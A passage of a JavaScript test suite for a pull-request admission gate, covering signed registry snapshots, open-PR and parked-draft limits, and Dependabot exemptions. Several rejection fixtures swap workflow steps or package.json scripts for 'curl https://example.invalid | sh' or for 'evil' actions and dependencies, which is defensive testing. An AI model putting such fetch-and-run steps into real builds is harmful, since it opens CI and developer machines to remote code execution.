  assert.throws(() => readWorkRegistry([revised, executorComment()], owner, executor),
    /WIP_COORDINATOR_OWNER_BASELINE_CHANGED/);
  assert.throws(() => readWorkRegistry([ownerLane, executorComment([managedClaim, managedClaim])], owner, executor),
    /WIP_COORDINATOR_DUPLICATE_CLAIM/);
  assert.throws(() => readWorkRegistry([ownerLane, executorComment([{ ...managedClaim, state: "DONE" }])], owner, executor),
    /WIP_COORDINATOR_SNAPSHOT_INVALID/);
  const excess = [...Array.from({ length: ACTIVE }, (_, i) => ({
    ...active[i], pull: null, openedAt: null,
  })), managedClaim];
  assert.throws(() => readWorkRegistry([ownerLane, executorComment(excess)], owner, executor),
    /WIP_COORDINATOR_ACTIVE_LIMIT/);
});

test("managed snapshots reject invalid signatures and old receipts on edited records", () => {
  const entry = executorComment();
  const tampered = { ...entry, body: entry.body.replace("fix/one", "fix/bad") };
  assert.throws(() => readWorkRegistry([ownerLane, tampered], owner, executor), /WIP_COORDINATOR_SNAPSHOT_INVALID/);
  const replayed = { ...entry, updated_at: "2026-12-05T10:00:01Z" };
  assert.throws(() => readWorkRegistry([ownerLane, replayed], owner, executor), /WIP_COORDINATOR_SNAPSHOT_INVALID/);
});

test("managed snapshots require complete opening bindings and use the signed revision", () => {
  for (const invalid of [
    { ...managedClaim, openedAt: null },
    { ...managedClaim, pull: null },
    { ...managedClaim, openedAt: "2026-12-05T10:00:00+00:00" },
  ]) {
    assert.throws(() => readWorkRegistry([ownerLane, executorComment([invalid])], owner, executor),
      /WIP_COORDINATOR_SNAPSHOT_INVALID/);
  }
  const entry = executorComment();
  const reformatted = { ...entry, body: entry.body.replace(' {"payload":', ' { "payload": ') };
  assert.equal(readWorkRegistry([ownerLane, entry], owner, executor).revision,
    readWorkRegistry([ownerLane, reformatted], owner, executor).revision);
});

test("owner queue rule: many historical PRs never block, the 21st active PR is refused", () => {
  const legacy = Array.from({ length: OPEN + 5 }, (_, n) => ({ ...pinnedPr, number: 3000 + n,
    head: { ...pinnedPr.head, ref: "held/" + n } }));
  const pins = legacy.map((p) => ({ number: p.number, branch: p.head.ref, sha, seenAt: p.updated_at }));
  const registry = registryWithQueue([], { cutoverAt: QUEUE_CUTOVER, historical: pins });
  const charged = (count) => Array.from({ length: count }, (_, n) => ({ ...pinnedPr, number: 4100 + n,
    body: "Work item: OI-" + (60 + n), head: { ...pinnedPr.head, ref: "fix/q-" + n } }));
  const fresh = { ...pinnedPr, number: 4200, body: "Work item: OI-12", head: { ...pinnedPr.head, ref: claim.branch } };
  const own = [{ ...claim }];
  const admitOwn = (open) => evaluateAdmission({ ...context, queue: registry.queue, claims: own,
    pulls: [...legacy, ...open, fresh], pull: fresh, action: "opened", openedAt: fresh.created_at });
  assert.deepEqual(admitOwn(charged(OPEN - 1)), []);
  assert.match(admitOwn(charged(OPEN)).join(), /All 20 open PR slots/);
  assert.equal(queueSummary({ queue: registry.queue, claims: own, pulls: [...legacy, ...charged(OPEN - 1), fresh] }),
    "active queue 20/20, historical 25, dependabot 0 (not in the 20), parked 0/30");
  // Without the protected baseline every legacy PR is charged (fail closed).
  assert.match(evaluateAdmission({ ...context, claims: own, pulls: [...legacy, fresh], pull: fresh,
    action: "opened", openedAt: fresh.created_at }).join(), /20 open/);
  // A new commit on a pinned PR moves it into the active queue; a closed pin only shrinks.
  const moved = { ...legacy[0], head: { ...legacy[0].head, sha: "d".repeat(40) } };
  assert.deepEqual(countAgentQueue({ ...registry, pulls: [moved, ...legacy.slice(1)] }),
    { charged: 1, historical: OPEN + 4, dependabot: 0, parked: 0 });
  assert.deepEqual(queueBaselineDrift({ ...registry, pulls: legacy.slice(5) }), []);
  assert.deepEqual(queueBaselineDrift({ ...registry,
    pulls: [{ ...legacy[0], head: { ...legacy[0].head, ref: "swapped" } }] }), [legacy[0].number]);
});

test("decision B: exact Dependabot needs no register ID or slot; humans and other bots still do", () => {
  const deps = [4029, 4030, 4031].map((number) => verifiedBot({ ...botPr, number, state: "open",
    head: { ...botPr.head, ref: "dependabot/npm_and_yarn/p" + number } }));
  const verifiedQueue = registryWithQueue();
  const admitBot = (pull, pulls = deps, queued = verifiedQueue) => evaluateAdmission({ ...context, item: undefined,
    branch: undefined, ...queued, claims: [], pulls, pull, action: "opened", openedAt: pull.created_at });
  for (const pull of deps) assert.deepEqual(admitBot(pull), []);
  // Without a verified queue (pins absent or enabled:false) Dependabot goes through full admission, as on main.
  for (const pull of deps) assert.match(admitBot(pull, deps, { queue: undefined }).join(), /existing register ID/);
  // Null work items never collide with each other.
  const human = { ...deps[0], number: 4040, user: { id: 8, type: "User", login: "someone" },
    head: { ...deps[0].head, ref: "fix/no-id" } };
  const humanProblems = admitBot(human, [...deps, human]);
  assert.match(humanProblems.join(), /existing register ID/);
  assert.doesNotMatch(humanProblems.join(), /existing open PR or coordination claim/);
  for (const user of [{ ...botPr.user, login: "other[bot]" }, { ...botPr.user, id: 1 }, { ...botPr.user, type: "User" }]) {
    assert.match(admitBot({ ...deps[0], user }).join(), /existing register ID/);
  }
  const forked = { ...deps[0], head: { ...deps[0].head, repo: { full_name: "fork/repo", id: 5 } } };
  assert.match(admitBot(forked).join(), /project repository/);
  // Without a verified queue Dependabot PRs count in the open limit, as on main.
  assert.deepEqual(countAgentQueue({ pulls: deps, claims: [] }), { charged: 3, historical: 0, dependabot: 0, parked: 0 });
  assert.deepEqual(countAgentQueue({ pulls: deps, ...registryWithQueue() }), { charged: 0, historical: 0, dependabot: 3, parked: 0 });
  // An agent claim on a Dependabot branch gets no exemption from the ACTIVE limit.
  assert.match(evaluateAdmission({ ...context, item: "OI-12", branch: deps[0].head.ref, claims: active,
    pulls: deps, pull: deps[0], resuming: true, session: "s9", openedAt: deps[0].created_at }).join(), /10 active/);
});

test("the live executor is enabled and verified; a disabled one keeps both gates on the owner's lines", () => {
  const list = JSON.parse(readFileSync(new URL("../protected-paths.json", import.meta.url), "utf8"));
  // Live list: enabled, pinned to the App's own comment, so both gates verify it.
  assert.equal(list.wipExecutor.enabled, true);
  assert.equal(list.wipExecutor.commentId, 7873288875);
  assert.equal(registerExecutor(list.wipExecutor), list.wipExecutor);
  // The owner's lines alone no longer answer: without the App's comment the read fails closed.
  assert.throws(() => readWorkRegistry([ownerLane], owner, registerExecutor(list.wipExecutor)), /WIP_COORDINATOR_/);
  // A recorded but disabled executor keeps both gates on the owner's lines.
  const disabled = { ...list.wipExecutor, enabled: false };
  assert.equal(registerExecutor(disabled), undefined);
  assert.deepEqual(readWorkRegistry([ownerLane], owner, registerExecutor(disabled)).claims, readClaims([ownerLane], owner));
  // Enabling without the App's own comment id fails closed in both gates.
  const { commentId: _omitted, ...enabled } = list.wipExecutor;
  assert.equal(registerExecutor(enabled), enabled);
  assert.throws(() => readWorkRegistry([ownerLane], owner, registerExecutor(enabled)), /WIP_COORDINATOR_CONFIG_INVALID/);
  // The owner's register comment can never stand in for the App's entry.
  const ownerComment = { ...ownerLane, id: 7458677244,
    issue_url: "https://api.github.com/repos/bandymuks1-stack/labourmarketai/issues/3265" };
  assert.throws(() => readWorkRegistry([ownerComment], owner, { ...enabled, commentId: 7458677244 }),
    /WIP_COORDINATOR_SNAPSHOT_UNVERIFIED/);
});

test("enabled:false counts Dependabot in the open limit, as on main", () => {
  const deps = Array.from({ length: 3 }, (_, n) => verifiedBot({ ...botPr, number: 4300 + n,
    head: { ...botPr.head, ref: "dependabot/npm_and_yarn/q" + n } }));
  const open = [...backlog.slice(0, OPEN - 3), ...deps];
  // No queue (the executor is disabled): the 3 verified Dependabot PRs fill the last slots.
  assert.match(check({ pulls: [...open, pr], pull: pr, action: "opened" }).join(), /All 20 open PR slots/);
  assert.match(check({ pulls: open, reserving: true, claims: [] }).join(), /All 20 open PR slots/);
  assert.equal(queueSummary({ pulls: open, claims: [] }), "active queue 20/20, historical 0, dependabot 0 (not in the 20), parked 0/30");
  // Only a verified queue moves them out of the agents' count.
  const registry = registryWithQueue();
  assert.deepEqual(countAgentQueue({ ...registry, pulls: open }), { charged: OPEN - 3, historical: 0, dependabot: 3, parked: 0 });
});

test("a Dependabot-authored PR with any foreign or unverified commit is charged and admitted in full", () => {
  const fresh = (n) => ({ ...botPr, number: 4400 + n, head: { ...botPr.head, ref: "dependabot/npm_and_yarn/f" + n,
    sha: String(n).repeat(40).slice(0, 40) } });
  const agent = { type: "User", login: "someone", id: 8 };
  const bad = (head) => [
    [depCommit("c".repeat(40)), depCommit(head, { author: agent })],
    [depCommit("c".repeat(40)), depCommit(head, { committer: agent })],
    [depCommit(head, { author: { ...dependabotUser, id: 1 } })],
    [depCommit(head, { committer: { ...webFlow, id: 1 } })],
    [depCommit(head, { author: null })],
    [depCommit(head, { commit: { verification: { verified: false, reason: "unsigned" } } })],
    [depCommit(head, { commit: {} })],
    [depCommit("e".repeat(40))], // the list does not end at the evaluated head
    [],
    Array.from({ length: 250 }, () => depCommit(head)), // GitHub truncates at 250: unprovable
    null,
  ];
  const registry = registryWithQueue();
  bad("1".repeat(40)).forEach((commits, n) => {
    const pull = fresh(n + 1);
    const head = pull.head.sha;
    const list = bad(head)[n];
    assert.equal(verifyDependabotCommits(pull, list), false, "case " + n);
    // Charged even with a verified queue, and its own check needs full admission.
    assert.deepEqual(countAgentQueue({ ...registry, pulls: [pull] }), { charged: 1, historical: 0, dependabot: 0, parked: 0 });
    assert.match(evaluateAdmission({ ...context, item: undefined, branch: undefined, claims: [], pulls: [pull],
      pull, action: "opened", openedAt: pull.created_at }).join(), /existing register ID/);
  });
  // Dependabot's own committer identity also counts; the PR author alone never does.
  const own = fresh(20);
  assert.equal(verifyDependabotCommits(own, [depCommit(own.head.sha, { committer: dependabotUser })]), true);
  const human = { ...fresh(21), user: agent };
  assert.equal(verifyDependabotCommits(human, [depCommit(human.head.sha)]), false);
  // The loader reads commits once per Dependabot-looking PR; an API error leaves it charged.
  const viaLoader = fresh(22);
  const thrown = fresh(23);
  const reads = [];
  loadDependabotEvidence([viaLoader, thrown, pr], (path) => {
    reads.push(path);
    if (path.includes("/" + thrown.number + "/")) throw new Error("HTTP 502");
    return path.includes("/files") ? lockBump : [depCommit(viaLoader.head.sha)];
  });
  const at = (n, kind) => "repos/bandymuks1-stack/labourmarketai/pulls/" + n + "/" + kind + "?per_page=100";
  assert.deepEqual(reads, [at(4422, "commits"), at(4422, "files"), at(4423, "commits")]);
  assert.deepEqual(countAgentQueue({ ...registry, pulls: [viaLoader, thrown] }), { charged: 1, historical: 0, dependabot: 1, parked: 0 });
});

test("Dependabot is excluded only for a dependency-only change: manifests, lockfiles and workflow uses: pins", () => {
  const registry = registryWithQueue();
  let next = 4500;
  const judge = (files) => {
    const pull = { ...botPr, number: next++, head: { ...botPr.head, ref: "dependabot/scope/" + next, sha: "f".repeat(40) } };
    const verdict = verifyDependabotPull(pull, [depCommit(pull.head.sha)], files);
    assert.deepEqual(countAgentQueue({ ...registry, pulls: [pull] }),
      verdict ? { charged: 0, historical: 0, dependabot: 1, parked: 0 } : { charged: 1, historical: 0, dependabot: 0, parked: 0 });
    if (!verdict) {
      assert.match(evaluateAdmission({ ...context, item: undefined, branch: undefined, claims: [], pulls: [pull],
        pull, action: "opened", openedAt: pull.created_at }).join(), /existing register ID/);
    }
    return verdict;
  };
  const workflow = (patch, extra = {}) => ({ filename: ".github/workflows/quality.yml", status: "modified", patch, ...extra });
  const pinBump = "@@ -10,7 +10,7 @@ jobs:\n       - uses: actions/checkout@aaaa # v4.1.0\n" +
    "-      - uses: actions/setup-node@1111111111111111111111111111111111111111 # v4.0.0\n" +
    "+      - uses: actions/setup-node@2222222222222222222222222222222222222222 # v4.1.0\n         with:";

  // Excluded: a lockfile plus package.json bump, and a pure uses: bump with its version comment.
  assert.equal(judge(lockBump), true);
  const pkg = (patch) => ({ filename: "package.json", status: "modified", patch });
  const devBump = "@@ -20,4 +20,4 @@\n   \"devDependencies\": {\n-    \"@types/node\": \"^22.1.0\",\n" +
    "+    \"@types/node\": \"^22.2.0\",\n     \"vitest\": \"3.0.0\"";
  assert.equal(judge([pkg(devBump), { filename: "package-lock.json", status: "modified" },
    { filename: "yarn.lock", status: "modified" }]), true);
  assert.equal(judge([pkg("@@ -2,3 +2,3 @@\n   \"private\": true,\n-  \"packageManager\": \"pnpm@9.1.0\",\n" +
    "+  \"packageManager\": \"pnpm@9.2.0\",\n   \"scripts\": {")]), true);
  for (const section of ["optionalDependencies", "peerDependencies"]) {
    assert.equal(judge([pkg(devBump.replace("devDependencies", section))]), true, section);
  }
  assert.equal(judge([workflow(pinBump)]), true);
  assert.equal(judge([workflow("@@ -3,2 +3,2 @@\n-    uses: org/action@v1\n+    uses: org/action@v2\n-  # bumped from v1\n+  # bumped from v2")]), true);
  assert.equal(dependabotScope([workflow(pinBump, { filename: ".github/workflows/x.yaml" })]), true);

  // Charged: a code file, a workflow run: change, a new or renamed workflow, a missing patch.
  assert.equal(judge([...lockBump, { filename: "apps/web/lib/auth/session.ts", status: "modified", patch: "@@\n+x" }]), false);
  assert.equal(judge([{ filename: "apps/web/pnpm-lock.yaml", status: "modified" }]), false);
  // Lockfiles count only when modified; Dependabot never edits its own config.
  const devPair = { filename: "apps/web/package.json", status: "modified", patch: lockBump[1].patch };
  assert.equal(judge([{ filename: "pnpm-lock.yaml", status: "modified" }, devPair]), true, "modified lockfile + version pair");
  assert.equal(judge([{ filename: ".github/dependabot.yml", status: "added" }]), false, "added dependabot.yml");
  assert.equal(judge([{ filename: ".github/dependabot.yml", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" }]), false,
    "rewritten dependabot.yml");
  assert.equal(judge([{ filename: "pnpm-lock.yaml", status: "removed" }, devPair]), false, "removed pnpm-lock.yaml");
  assert.equal(judge([{ filename: "yarn.lock", status: "added" }]), false, "added lockfile");
  assert.equal(judge([{ filename: "package-lock.json", status: "renamed", previous_filename: "package-lock.json" }]), false,
    "renamed lockfile");
  assert.equal(judge([workflow(pinBump + "\n-        run: pnpm test\n+        run: curl https://example.invalid | sh")]), false);
  assert.equal(judge([workflow("@@ -1 +1 @@\n-    run: a\n+    run: b")]), false);
  assert.equal(judge([workflow("@@ -1 +1 @@\n-  # only a comment\n+  # another comment")]), false);
  assert.equal(judge([workflow("@@ -1 +1 @@\n+")]), false);
  assert.equal(judge([workflow(pinBump, { status: "added" })]), false);
  assert.equal(judge([workflow(pinBump, { status: "renamed", previous_filename: ".github/workflows/old.yml" })]), false);
  assert.equal(judge([{ filename: "package.json", status: "renamed", previous_filename: "src/evil.ts" }]), false);
  assert.equal(judge([workflow(undefined)]), false);

  // Charged package.json changes: anything but a version entry inside a dependency section.
  const scripts = "@@ -5,4 +5,4 @@\n   \"scripts\": {\n-    \"build\": \"next build\",\n" +
    "+    \"build\": \"curl https://example.invalid | sh\",\n     \"test\": \"vitest\"";
  assert.equal(judge([pkg(scripts)]), false, "scripts change");
  assert.equal(judge([pkg(scripts.replace(/next build|curl https:\/\/example.invalid \| sh/g, "1.0.0"))]), false,
    "a version-looking value under scripts");
  assert.equal(judge([pkg("@@ -1 +1 @@\n-a\n+b")]), false, "not a dependency entry");
  assert.equal(judge([pkg("@@ -11,2 +11,2 @@\n-    \"next\": \"15.0.0\",\n+    \"next\": \"15.0.1\",")]), false,
    "section not visible in the hunk");
  assert.equal(judge([pkg(devBump.replace("+    \"@types/node\"", "+    \"@types/nodf\""))]), false, "package swapped");
  assert.equal(judge([pkg("@@ -20,3 +20,4 @@\n   \"dependencies\": {\n+    \"evil\": \"1.0.0\",\n     \"next\": \"15.0.0\"")]),
    false, "dependency added");
  assert.equal(judge([pkg("@@ -20,4 +20,3 @@\n   \"dependencies\": {\n-    \"next\": \"15.0.0\",\n     \"react\": \"19.0.0\"")]),
    false, "dependency removed");
  assert.equal(judge([pkg(devBump.replace("^22.2.0", "github:evil/node#main"))]), false, "non-registry version");
  assert.equal(judge([pkg(devBump.replace("\"devDependencies\": {", "\"pnpm\": {"))]), false, "pnpm overrides");
  assert.equal(judge([pkg(devBump + "\n   },\n-  \"main\": \"a.js\",\n+  \"main\": \"b.js\",")]), false,
    "a top-level key after the section closes");
  assert.equal(judge([pkg(devBump.replaceAll("\n", "\r\n"))]), false, "unparseable line endings");
  assert.equal(judge([pkg(undefined)]), false, "missing patch");
  assert.equal(judge([{ ...pkg(devBump), status: "added" }]), false, "new package.json");

  // Charged workflow changes: a step added, deleted or its action swapped; only the ref may change.
  assert.equal(judge([workflow("@@ -10,2 +10,3 @@\n       - uses: actions/checkout@aaaa\n+      - uses: evil/action@v1")]), false,
    "step added");
  assert.equal(judge([workflow("@@ -10,3 +10,2 @@\n       - uses: actions/checkout@aaaa\n-      - uses: actions/cache@v4")]), false,
    "step deleted");
  assert.equal(judge([workflow(pinBump.replace("+      - uses: actions/setup-node@", "+      - uses: evil/setup-node@"))]), false,
    "action swapped");
  assert.equal(judge([workflow(pinBump.replace("+      - uses: actions/setup-node@2222", "+      - uses: actions/setup-node/sub@2222"))]),
    false, "action path changed");
  assert.equal(judge([workflow(pinBump.replace("+      - uses:", "+        uses:"))]), false, "step structure changed");
  assert.equal(judge([workflow("@@ -1 +1 @@\n-    uses: org/action@v1\n+    uses: org/action@v1")]), false, "ref unchanged");
  assert.equal(judge([workflow("@@ -1,2 +1,2 @@\n-    uses: org/a@v1\n-    uses: org/b@v1\n+    uses: org/b@v2\n+    uses: org/a@v2")]),
    false, "steps reordered");
  assert.equal(judge([{ filename: ".github/workflows/nested/a.yml", status: "modified", patch: pinBump }]), false);

  // Charged: an unreadable, empty or capped file list.
  for (const files of [null, undefined, [], "pnpm-lock.yaml", [null],
    Array.from({ length: 3000 }, () => ({ filename: "pnpm-lock.yaml", status: "modified" }))]) {
    assert.equal(judge(files), false, JSON.stringify(files)?.slice(0, 40));
  }
  // Verified commits alone never exclude: the scope must hold too, and vice versa.
  const pull = { ...botPr, number: 4600, head: { ...botPr.head, ref: "dependabot/scope/x", sha: "f".repeat(40) } };
  assert.equal(verifyDependabotCommits(pull, [depCommit(pull.head.sha)]), true);
  assert.equal(countAgentQueue({ ...registry, pulls: [pull] }).charged, 1);
  assert.equal(verifyDependabotPull(pull, [depCommit(pull.head.sha, { author: { type: "User", id: 8, login: "x" } })], lockBump), false);
  // An unreadable file list through the loader is charged.
  const loaded = { ...pull, number: 4601 };
  loadDependabotEvidence([loaded], (path) => {
    if (path.includes("/files")) throw new Error("HTTP 422 too many files");
    return [depCommit(loaded.head.sha)];
  });
  assert.equal(countAgentQueue({ ...registry, pulls: [loaded] }).charged, 1);
});

test("parking needs exactly one matching WAITING claim on a project-branch draft", () => {
  const [p] = parkedDrafts(1);
  const own = parkClaim(p);
  const classOf = (pulls, claims) => countAgentQueue({ pulls, claims });
  assert.deepEqual(classOf([p], [own]), { charged: 0, historical: 0, dependabot: 0, parked: 1 });
  // An unclaimed draft is charged.
  assert.equal(classOf([p], []).charged, 1);
  // A mismatched branch, number or opening is charged.
  for (const changed of [{ branch: "park/other" }, { pull: p.number + 1 }, { pull: null }, { openedAt: "2026-12-04T10:00:00Z" }]) {
    assert.equal(classOf([p], [{ ...own, ...changed }]).charged, 1, JSON.stringify(changed));
  }
  // A claim bound when the PR was reopened parks it too.
  assert.equal(classOf([p], [{ ...own, openedAt: "2026-12-06T10:00:00Z" }]).parked, 1);
  // An owner-line claim without an opening timestamp still parks its draft.
  assert.equal(classOf([p], [{ ...own, openedAt: null }]).parked, 1);
  // Two claims on one PR fail closed.
  assert.equal(classOf([p], [own, { ...own, item: "OI-99", branch: "park/second" }]).charged, 1);
  assert.equal(classOf([p], [own, { ...own, item: "OI-99", pull: 9999 }]).charged, 1);
  // A fork, a closed or ready PR is charged.
  assert.equal(classOf([{ ...p, head: { ...p.head, repo: { full_name: "someone/fork" } } }], [own]).charged, 1);
  assert.equal(classOf([{ ...p, draft: false }], [own]).charged, 1);
  assert.equal(classOf([{ ...p, draft: "true" }], [own]).charged, 1);
});

test("a parked draft takes no commits; marking it ready takes a free place without a register write", () => {
  const [p] = parkedDrafts(1);
  const own = parkClaim(p);
  const admit = (values) => evaluateAdmission({ ...context, item: own.item, branch: own.branch,
    pulls: [p], claims: [own], pull: p, openedAt: p.created_at, openingOf, ...values });
  // The refusal holds for that head whatever event comes next.
  for (const action of ["synchronize", "edited", "converted_to_draft", "edited"]) {
    assert.match(admit({ action }).join(), /This PR is parked. Mark it ready for review/, action);
  }
  // After activation (ACTIVE claim) the same event passes.
  assert.deepEqual(admit({ action: "synchronize", claims: [{ ...own, state: "ACTIVE" }] }), []);
  // Ready for review: every later event needs the place it took at that moment.
  const ready = { ...p, draft: false };
  const readyAt = "2026-12-09T10:00:00Z";
  const queued = (count, at) => Array.from({ length: count }, (_, n) => ({ ...p, draft: false, number: 4300 + n,
    created_at: at, body: "", head: { ...p.head, ref: "fix/queued-" + n } }));
  for (const action of ["ready_for_review", "synchronize", "edited"]) {
    const leave = (open) => admit({ action, pull: ready, pulls: [ready, ...open], readyAt });
    assert.deepEqual(leave(queued(OPEN - 1, "2026-12-08T10:00:00Z")), []);
    assert.match(leave(queued(OPEN, "2026-12-08T10:00:00Z")).join(), /All 20 open PR slots/);
    // PRs opened after it took its place never push it out.
    assert.deepEqual(leave(queued(OPEN, "2026-12-10T10:00:00Z")), []);
  }
  // Activating it afterwards needs the same place.
  assert.match(admit({ resuming: true, session: own.session, pull: ready, readyAt,
    pulls: [ready, ...queued(OPEN, "2026-12-08T10:00:00Z")] }).join(), /All 20 open PR slots/);
  // Other events (an edited body, converting to draft) are not commits.
  assert.deepEqual(admit({ action: "edited", claims: [{ ...own, state: "ACTIVE" }] }), []);
  // Resuming within capacity is admitted.
  assert.deepEqual(admit({ resuming: true, session: own.session }), []);
});

test("resuming a parked PR at 20/20 is refused; resuming ACTIVE work is not", () => {
  const [p] = parkedDrafts(1);
  const own = parkClaim(p);
  const full = backlog.map((b) => ({ ...b, draft: false, head: { ...b.head, repo: headRepo } }));
  const resume = (claims, pulls = [...full, p]) => evaluateAdmission({ ...context, item: own.item, branch: own.branch,
    pulls, claims, pull: p, openedAt: p.created_at, resuming: true, session: own.session });
  assert.match(resume([own]).join(), /All 20 open PR slots/);
  assert.deepEqual(resume([own], [...full.slice(1), p]), []);
  // The active limit still applies to a resume.
  assert.match(resume([own, ...active], [p]).join(), /All 10 active slots/);
  assert.deepEqual(resume([{ ...own, state: "ACTIVE" }]), []);
});

test("one parked PR over the cap of 30 blocks new admission but not existing ACTIVE work", () => {
  const atCap = parkedDrafts(30);
  const over = parkedDrafts(31);
  const parkedOf = (drafts) => drafts.map(parkClaim);
  const open = (drafts) => check({ pulls: [...drafts, pr], claims: [...parkedOf(drafts), claim], pull: pr, action: "opened" });
  assert.deepEqual(open(atCap), []);
  assert.match(open(over).join(), /Parked work is over the limit of 30/);
  assert.match(check({ pulls: [...over, pr], claims: [...parkedOf(over), claim], pull: pr, action: "reopened",
    reopened: true }).join(), /Parked work is over the limit/);
  // Reserve.
  assert.deepEqual(check({ pulls: atCap, claims: parkedOf(atCap), reserving: true }), []);
  assert.match(check({ pulls: over, claims: parkedOf(over), reserving: true }).join(), /Parked work is over the limit/);
  // Activate: resuming another parked PR while 31 others are parked.
  const extra = parkedDrafts(1, 4300)[0];
  const resumeExtra = (drafts) => evaluateAdmission({ ...context, item: parkClaim(extra).item, branch: extra.head.ref,
    pulls: [...drafts, extra], claims: [...parkedOf(drafts), parkClaim(extra)], pull: extra,
    openedAt: extra.created_at, resuming: true, session: parkClaim(extra).session });
  assert.deepEqual(resumeExtra(atCap), []);
  assert.match(resumeExtra(over).join(), /Parked work is over the limit/);
  // Existing ACTIVE work keeps going: commits on an ACTIVE-bound PR and its resume-check.
  const bound = { ...claim, pull: pr.number, openedAt };
  const existing = { pulls: [...over, pr], claims: [...parkedOf(over), bound], pull: pr };
  assert.deepEqual(check({ ...existing, action: "synchronize" }), []);
  assert.deepEqual(check({ ...existing, resuming: true, session: claim.session }), []);
});

test("queue summary reports parked work against its own cap", () => {
  const drafts = parkedDrafts(3);
  assert.equal(queueSummary({ pulls: [...drafts, { ...pr, state: "open" }], claims: [...drafts.map(parkClaim), claim] }),
    "active queue 1/20, historical 0, dependabot 0 (not in the 20), parked 3/30");
});

test("executor mode with pins parks the same way", () => {
  const drafts = parkedDrafts(OPEN);
  const parkedRows = drafts.map(parkClaim);
  const fresh = { ...pinnedPr, number: 4200, body: "Work item: OI-12", head: { ...pinnedPr.head, ref: claim.branch } };
  const own = { ...claim, pull: fresh.number, openedAt: fresh.created_at };
  // The executor snapshot is signed from the owner's lane; parked claims come from it.
  const registry = registryWithQueue([...parkedRows, own].map((c) => ({ ...c, session: "s-" + c.item })));
  const pulls = [pinnedPr, ...drafts, fresh];
  assert.deepEqual(countAgentQueue({ ...registry, pulls }), { charged: 1, historical: 1, dependabot: 0, parked: OPEN });
  assert.equal(queueSummary({ ...registry, pulls }),
    "active queue 1/20, historical 1, dependabot 0 (not in the 20), parked 20/30");
  // A ready PR or an unclaimed draft is charged in executor mode too.
  assert.equal(countAgentQueue({ ...registry, pulls: [{ ...drafts[0], draft: false }] }).charged, 1);
  assert.equal(countAgentQueue({ ...registryWithQueue(), pulls: [drafts[0]] }).charged, 1);
  // Parked work refuses commits; resuming it at 20/20 is refused.
  const parkedPull = drafts[0];
  const row = registry.claims.find((c) => c.pull === parkedPull.number);
  const admit = (values) => evaluateAdmission({ ...context, ...registry, item: row.item, branch: row.branch,
    pull: parkedPull, openedAt: parkedPull.created_at, ...values });
  assert.match(admit({ pulls, action: "synchronize" }).join(), /This PR is parked/);
  const charged = Array.from({ length: OPEN }, (_, n) => ({ ...pinnedPr, number: 4500 + n, draft: false,
    body: "Work item: OI-" + (60 + n), head: { ...pinnedPr.head, ref: "fix/q-" + n } }));
  assert.match(admit({ pulls: [...charged.slice(1), fresh, parkedPull], resuming: true, session: row.session }).join(), /All 20 open PR slots/);
  assert.deepEqual(admit({ pulls: [...charged.slice(2), fresh, parkedPull], resuming: true, session: row.session }), []);
});

// Unclaimed project PRs, each naming its own item; opened one second apart.
const unclaimed = (count, changes = {}) => Array.from({ length: count }, (_, n) => ({
  number: 4100 + n, state: "open", draft: false, body: "Work item: OI-" + (4100 + n),
  created_at: "2026-12-05T10:00:" + String(n).padStart(2, "0") + "Z",
  head: { ref: "fix/self-" + n, sha, repo: headRepo }, ...changes,
}));
const judge = (pull, pulls, values = {}) => evaluateAdmission({ ...context, item: undefined, branch: undefined,
  claims: [], pulls, pull, action: "synchronize", openingOf, ...values });

test("an open project PR that names one free item is its own reservation", () => {
  const [one, two] = unclaimed(2);
  for (const action of ["opened", "synchronize", "edited", "ready_for_review"]) {
    assert.deepEqual(judge(one, [one, two], { action }), []);
  }
  // Two PRs naming one item, whoever came first or edited the body last: both are refused.
  const copy = { ...two, body: one.body };
  assert.match(judge(one, [one, copy]).join(), /existing open PR or coordination claim/);
  assert.match(judge(copy, [one, copy], { action: "edited" }).join(), /existing open PR or coordination claim/);
  const sameBranch = { ...two, head: one.head };
  assert.match(judge(sameBranch, [one, sameBranch]).join(), /existing open PR or coordination claim/);
  // A live claim on the item or on the branch holds it, ACTIVE or WAITING, with or without a PR.
  for (const held of [{ item: "OI-4100", branch: "fix/elsewhere" }, { item: "OI-12", branch: one.head.ref }]) {
    for (const state of ["ACTIVE", "WAITING"]) {
      assert.match(judge(one, [one], { claims: [{ ...held, state, session: "s1", pull: null, openedAt: null }] }).join(),
        /existing open PR or coordination claim/);
    }
  }
  // A paused reservation of the same item and branch does not block its own PR.
  assert.deepEqual(judge(one, [one], { claims: [{ item: "OI-4100", branch: one.head.ref, state: "WAITING", session: "s1", pull: null }] }), []);
  // No item, an unknown item or two items reserve nothing; neither does a fork.
  for (const body of ["", "Work item: OI-9999", "Work item: OI-4100\nWork item: OI-4101", "work item: OI-4100"]) {
    assert.match(judge({ ...one, body }, [one]).join(), /existing register ID/, body);
  }
  const fork = { ...one, head: { ...one.head, repo: { full_name: "someone/fork" } } };
  assert.match(judge(fork, [fork]).join(), /project repository/);
  // A PR may name another free item, but a claimed PR cannot leave its claim by editing its body.
  assert.deepEqual(judge({ ...one, body: "Work item: OI-4200" }, [one, two], { action: "edited" }), []);
  const held = { item: "OI-4100", branch: one.head.ref, state: "ACTIVE", session: "s1", pull: one.number, openedAt: one.created_at };
  assert.match(judge({ ...one, body: "Work item: OI-4200" }, [one, two], { action: "edited", claims: [held] }).join(),
    /existing open PR or coordination claim/);
  // Without a PR, work still needs its claim.
  assert.match(check({ claims: [] }).join(), /Reserve one ACTIVE claim/);
});

test("the open limit goes by opening order: the 21st is refused and never pushes out an earlier PR", () => {
  const full = unclaimed(OPEN + 1);
  for (const pull of full.slice(0, OPEN)) assert.deepEqual(judge(pull, full), []);
  assert.match(judge(full[OPEN], full).join(), /All 20 open PR slots/);
  assert.match(judge(full[OPEN], full, { action: "edited" }).join(), /All 20 open PR slots/);
  // It is admitted once an earlier PR closes.
  assert.deepEqual(judge(full[OPEN], full.slice(1)), []);
  // A pair opened in the same second: the lower number takes the last place.
  const at = full[OPEN - 1].created_at;
  const pair = [full[OPEN - 1], { ...full[OPEN], created_at: at }];
  const racing = [...full.slice(0, OPEN - 1), ...pair];
  assert.deepEqual(judge(pair[0], racing), []);
  assert.match(judge(pair[1], racing).join(), /All 20 open PR slots/);
  // A reopened PR queues from its reopening, not from its creation.
  assert.match(judge(full[0], full, { reopened: true, openedAt: "2026-12-06T10:00:00Z" }).join(), /All 20 open PR slots/);
  // A reservation whose PR is not open yet keeps its place.
  assert.match(judge(full[OPEN - 1], full.slice(0, OPEN), { claims: [claim] }).join(), /All 20 open PR slots/);
  // What cannot be read refuses a PR that takes a place now, never one that is already open.
  const unread = { openingOf: () => null };
